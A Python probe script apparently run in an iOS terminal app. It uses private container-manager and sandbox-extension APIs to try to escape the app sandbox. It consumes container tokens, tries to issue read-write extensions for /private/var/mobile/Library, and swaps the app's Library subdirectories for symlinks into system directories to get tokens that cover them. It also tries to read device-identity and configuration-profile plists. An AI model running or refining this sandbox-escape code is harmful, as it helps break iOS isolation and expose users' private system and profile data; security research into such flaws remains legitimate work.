#!/usr/bin/env python3
"""mg_probe.py v3.7 — APP_DATA token + rename tests + issue_file"""
import ctypes, errno, os, sys
try:
    import plistlib
except ImportError:
    plistlib = None

LIB = "/private/var/mobile/Library"
CF2 = "/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.configurationprofiles/Library/ConfigurationProfiles"

cm   = ctypes.CDLL('/usr/lib/system/libsystem_containermanager.dylib')
xpc  = ctypes.CDLL('/usr/lib/system/libxpc.dylib')
libc = ctypes.CDLL('libSystem.dylib')

libc.sandbox_extension_consume.restype  = ctypes.c_int64
libc.sandbox_extension_consume.argtypes = [ctypes.c_char_p]
libc.sandbox_extension_release.restype  = ctypes.c_int
libc.sandbox_extension_release.argtypes = [ctypes.c_int64]
libc.free.argtypes                      = [ctypes.c_void_p]

try:
    libc.sandbox_extension_issue_file.restype = ctypes.c_void_p
    libc.sandbox_extension_issue_file.argtypes = [ctypes.c_char_p, ctypes.c_char_p, ctypes.c_uint32]
    HAS_ISSUE = True
except Exception:
    HAS_ISSUE = False

xpc.xpc_array_create.restype        = ctypes.c_void_p
xpc.xpc_array_create.argtypes       = [ctypes.c_void_p, ctypes.c_size_t]
xpc.xpc_string_create.restype       = ctypes.c_void_p
xpc.xpc_string_create.argtypes      = [ctypes.c_char_p]
xpc.xpc_array_append_value.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
xpc.xpc_release.argtypes            = [ctypes.c_void_p]

cm.container_query_create.restype                 = ctypes.c_void_p
cm.container_query_create.argtypes                = []
cm.container_query_set_class.argtypes             = [ctypes.c_void_p, ctypes.c_uint64]
cm.container_query_set_group_identifiers.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
cm.container_query_operation_set_part.argtypes    = [ctypes.c_void_p, ctypes.c_uint64]
cm.container_query_operation_set_flags.argtypes   = [ctypes.c_void_p, ctypes.c_uint64]
cm.container_query_get_single_result.restype      = ctypes.c_void_p
cm.container_query_get_single_result.argtypes     = [ctypes.c_void_p]
cm.container_query_free.argtypes                  = [ctypes.c_void_p]
cm.container_object_get_path.restype              = ctypes.c_char_p
cm.container_object_get_path.argtypes             = [ctypes.c_void_p]
cm.container_copy_sandbox_token.restype           = ctypes.c_void_p
cm.container_copy_sandbox_token.argtypes          = [ctypes.c_void_p]
cm.container_object_free.argtypes                 = [ctypes.c_void_p]

HAS_SET_IDS = hasattr(cm, 'container_query_set_identifiers')
if HAS_SET_IDS:
    cm.container_query_set_identifiers.argtypes = [ctypes.c_void_p, ctypes.c_void_p]


def q2(klass, ids=None, part=None, flags=None, use_ids=False):
    qq = cm.container_query_create()
    if not qq:
        return None, None, "qq=NULL"
    cm.container_query_set_class(qq, klass)
    if ids is not None:
        arr = xpc.xpc_array_create(None, 0)
        for g in ids:
            sv = xpc.xpc_string_create(g.encode())
            xpc.xpc_array_append_value(arr, sv)
            xpc.xpc_release(sv)
        if use_ids and HAS_SET_IDS:
            cm.container_query_set_identifiers(qq, arr)
        else:
            cm.container_query_set_group_identifiers(qq, arr)
        xpc.xpc_release(arr)
    if part is not None:
        cm.container_query_operation_set_part(qq, part)
    if flags is not None:
        cm.container_query_operation_set_flags(qq, flags)
    obj = cm.container_query_get_single_result(qq)
    if not obj:
        cm.container_query_free(qq)
        return None, None, "NULL"
    p = cm.container_object_get_path(obj)
    t = cm.container_copy_sandbox_token(obj)
    if p is None:
        path = None
    elif isinstance(p, bytes):
        path = p.decode(errors="replace")
    else:
        path = ctypes.string_at(p).decode(errors="replace")
    tok = None
    if t:
        try:
            tok = ctypes.string_at(t).decode(errors="replace")
        finally:
            libc.free(t)
    cm.container_object_free(obj)
    cm.container_query_free(qq)
    return path, tok, None


def section(name):
    print("\n" + "=" * 55, flush=True)
    print(name, flush=True)
    print("=" * 55, flush=True)


def detect_bundle_id():
    if plistlib is None:
        return None, None
    exe = sys.executable
    cands = []
    if exe and ".app/" in exe:
        cands.append(exe[:exe.index(".app/") + 5] + "/Info.plist")
    cands.append("/private/var/containers/Bundle/Application/62FC8EC8-08DD-4D88-9BC4-470BB5E57924/LibTerm.app/Info.plist")
    for p in cands:
        if os.path.exists(p):
            try:
                with open(p, "rb") as f:
                    pl = plistlib.loads(f.read())
                bid = pl.get("CFBundleIdentifier")
                if bid:
                    return bid, p
            except Exception:
                pass
    return None, None


def get_container_root():
    cwd = os.getcwd()
    for suffix in ["/Documents", "/Library", "/tmp"]:
        if cwd.endswith(suffix):
            return os.path.dirname(cwd)
    return cwd


def try_read(p, lbl, n=200):
    try:
        with open(p, "rb") as f:
            data = f.read(n)
        print("  READ OK  %-40s (%d bytes)" % (lbl, len(data)), flush=True)
        return True
    except OSError as e:
        print("  READ ERR %-40s errno=%d (%s)" % (lbl, e.errno, errno.errorcode.get(e.errno, "?")), flush=True)
        return False


def cleanup_dir(path):
    if os.path.islink(path) or os.path.isfile(path):
        os.unlink(path)
    elif os.path.isdir(path):
        import shutil
        shutil.rmtree(path)


print("=" * 60, flush=True)
print("v3.7 — APP_DATA token + rename tests + issue_file", flush=True)
print("=" * 60, flush=True)
print("HAS_SET_IDS: %s   HAS_ISSUE: %s" % (HAS_SET_IDS, HAS_ISSUE), flush=True)

section("A. Bundle ID")
bid, plist_path = detect_bundle_id()
print("  bundle_id: %r" % bid, flush=True)

if not bid:
    print("  FATAL: cannot detect bundle_id", flush=True)
    sys.exit(1)

section("B. Confirm APP_DATA token (class=2 part=0)")
app_tok = None
for flags in [0x900000001, 0x900000000, 0x8100000000]:
    p, t, e = q2(2, [bid], part=0, flags=flags, use_ids=True)
    tl = len(t) if t else 0
    print("  flags=%s tok=%d path=%s" % (hex(flags), tl, p), flush=True)
    if tl > 0 and app_tok is None:
        app_tok = t
        print("    ^ SAVED as app_tok", flush=True)

section("C. Consume APP_DATA token — does it grant mobile/Library?")
if app_tok:
    print("  token preview: %s..." % app_tok[:80], flush=True)
    h = libc.sandbox_extension_consume(app_tok.encode())
    print("  handle: %d" % h, flush=True)
    if h >= 0:
        try:
            entries = os.listdir(LIB)
            print("  ★★★ mobile/Library LISTDIR OK: %d entries" % len(entries), flush=True)
            for e in entries[:10]:
                print("    - %s" % e, flush=True)
        except OSError as e:
            print("  mobile/Library still denied: errno=%d (%s)" % (e.errno, errno.errorcode.get(e.errno, "?")), flush=True)
        try:
            entries = os.listdir(CF2)
            print("  ★★★ CF2 LISTDIR OK: %d entries" % len(entries), flush=True)
        except OSError as e:
            print("  CF2 still denied: errno=%d" % e.errno, flush=True)
        libc.sandbox_extension_release(h)
        print("  released %d" % h, flush=True)
else:
    print("  no token to consume", flush=True)

section("D. sandbox_extension_issue_file test")
if HAS_ISSUE:
    for cls in [b"com.apple.app-sandbox.read-write", b"com.apple.app-sandbox.read"]:
        tok_ptr = libc.sandbox_extension_issue_file(cls, LIB.encode(), 0)
        if tok_ptr:
            tok_str = ctypes.string_at(tok_ptr).decode(errors="replace")
            print("  issue(%s, LIB) -> %s..." % (cls.decode(), tok_str[:80]), flush=True)
            libc.free(tok_ptr)
        else:
            e = ctypes.get_errno() if hasattr(ctypes, "get_errno") else None
            print("  issue(%s, LIB) -> NULL (errno=%s)" % (cls.decode(), e), flush=True)
else:
    print("  sandbox_extension_issue_file not available", flush=True)

section("E. Rename tests on Library subdirs")
root = get_container_root()
print("  container_root: %s" % root, flush=True)

subdirs = [
    ("Caches", 3),
    ("Preferences", 2),
    ("WebKit", None),
    ("Cookies", None),
    ("Application Support", None),
]

for subdir, known_part in subdirs:
    path = os.path.join(root, "Library", subdir)
    bak = path + ".probe_bak"
    print("\n  === %s (part=%s) ===" % (subdir, known_part), flush=True)

    if not os.path.exists(path) and not os.path.islink(path):
        print("    not exists", flush=True)
        continue

    # Cleanup stale
    try:
        if os.path.islink(path):
            os.unlink(path)
            print("    cleaned stale symlink", flush=True)
        if os.path.lexists(bak):
            cleanup_dir(bak)
            print("    cleaned stale bak", flush=True)
    except OSError as e:
        print("    cleanup fail: %s" % e, flush=True)
        continue

    # Try rename
    try:
        os.rename(path, bak)
        print("    RENAME OK", flush=True)
    except OSError as e:
        print("    RENAME FAIL errno=%d (%s)" % (e.errno, errno.errorcode.get(e.errno, "?")), flush=True)
        continue

    # Symlink + query
    try:
        os.symlink(LIB, path)
        parts_to_try = [known_part] if known_part is not None else [0, 1, 2, 3]
        for part in parts_to_try:
            for flags in [0x8100000000, 0x900000001, 0x900000000]:
                p, t, e = q2(2, [bid], part=part, flags=flags, use_ids=True)
                tl = len(t) if t else 0
                tp = [x for x in (t or "").split(";") if x.startswith("/")]
                match = any(LIB in x for x in tp)
                print("    part=%d flags=%s tok=%d path=%s%s" % (
                    part, hex(flags), tl, p or "", " ★MATCH" if match else ""), flush=True)
    finally:
        try:
            if os.path.islink(path):
                os.unlink(path)
            if os.path.lexists(bak):
                os.rename(bak, path)
            print("    restored", flush=True)
        except OSError as e:
            print("    RESTORE FAIL: %s" % e, flush=True)

section("F. Known readable files")
try_read(LIB + "/Caches", "LIB/Caches")
try_read("/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.mobilegestaltcache/Library/Caches/com.apple.MobileGestalt.plist", "MG plist")
try_read(CF2 + "/CloudConfigurations.plist", "CF2/CloudConfigurations")
try_read(CF2 + "/ProfileMetadata.plist", "CF2/ProfileMetadata")

section("G. Cleanup check")
for subdir, _ in subdirs:
    path = os.path.join(root, "Library", subdir)
    bak = path + ".probe_bak"
    status = []
    if os.path.lexists(path):
        status.append("exists")
    if os.path.islink(path):
        status.append("symlink->%s" % os.readlink(path))
    if os.path.lexists(bak):
        status.append("BAK-STILL-THERE")
    print("  %-25s %s" % (subdir, " ".join(status) or "MISSING!"), flush=True)

print("\n=== DONE ===", flush=True)